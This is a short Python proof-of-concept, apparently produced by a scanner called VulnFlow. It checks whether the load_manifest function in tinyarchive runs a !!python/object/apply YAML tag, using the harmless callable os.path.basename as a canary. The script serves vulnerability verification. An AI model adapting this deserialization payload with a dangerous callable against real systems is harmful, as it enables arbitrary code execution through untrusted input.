"""VulnFlow PoC for finding 7220c9249cdfce2b (CWE-502 at tinyarchive/__init__.py:29).

Canary: a YAML document asking the loader to *call* the harmless function
os.path.basename on a path ending in a random token.
A safe loader refuses the python/object tag; an unsafe loader calls the
function, proving that untrusted YAML can invoke arbitrary callables.
Assumed signature: load_manifest(text) -- edit the call if it differs.
"""
import secrets
import sys

from tinyarchive import load_manifest as target

token = f"vulnflow-canary-{secrets.token_hex(8)}"
document = f'canary: !!python/object/apply:os.path.basename ["/vulnflow/{token}"]\n'

try:
    result = target(document)
except Exception as exc:
    print(f"VULNFLOW_RESULT not_reproduced loader refused the tag: {type(exc).__name__}")
    sys.exit(1)

value = result.get("canary") if isinstance(result, dict) else None
if value == token:
    print("VULNFLOW_RESULT reproduced loader invoked os.path.basename from attacker-controlled input")
    sys.exit(0)
print(f"VULNFLOW_RESULT not_reproduced loader returned {value!r}")
sys.exit(1)
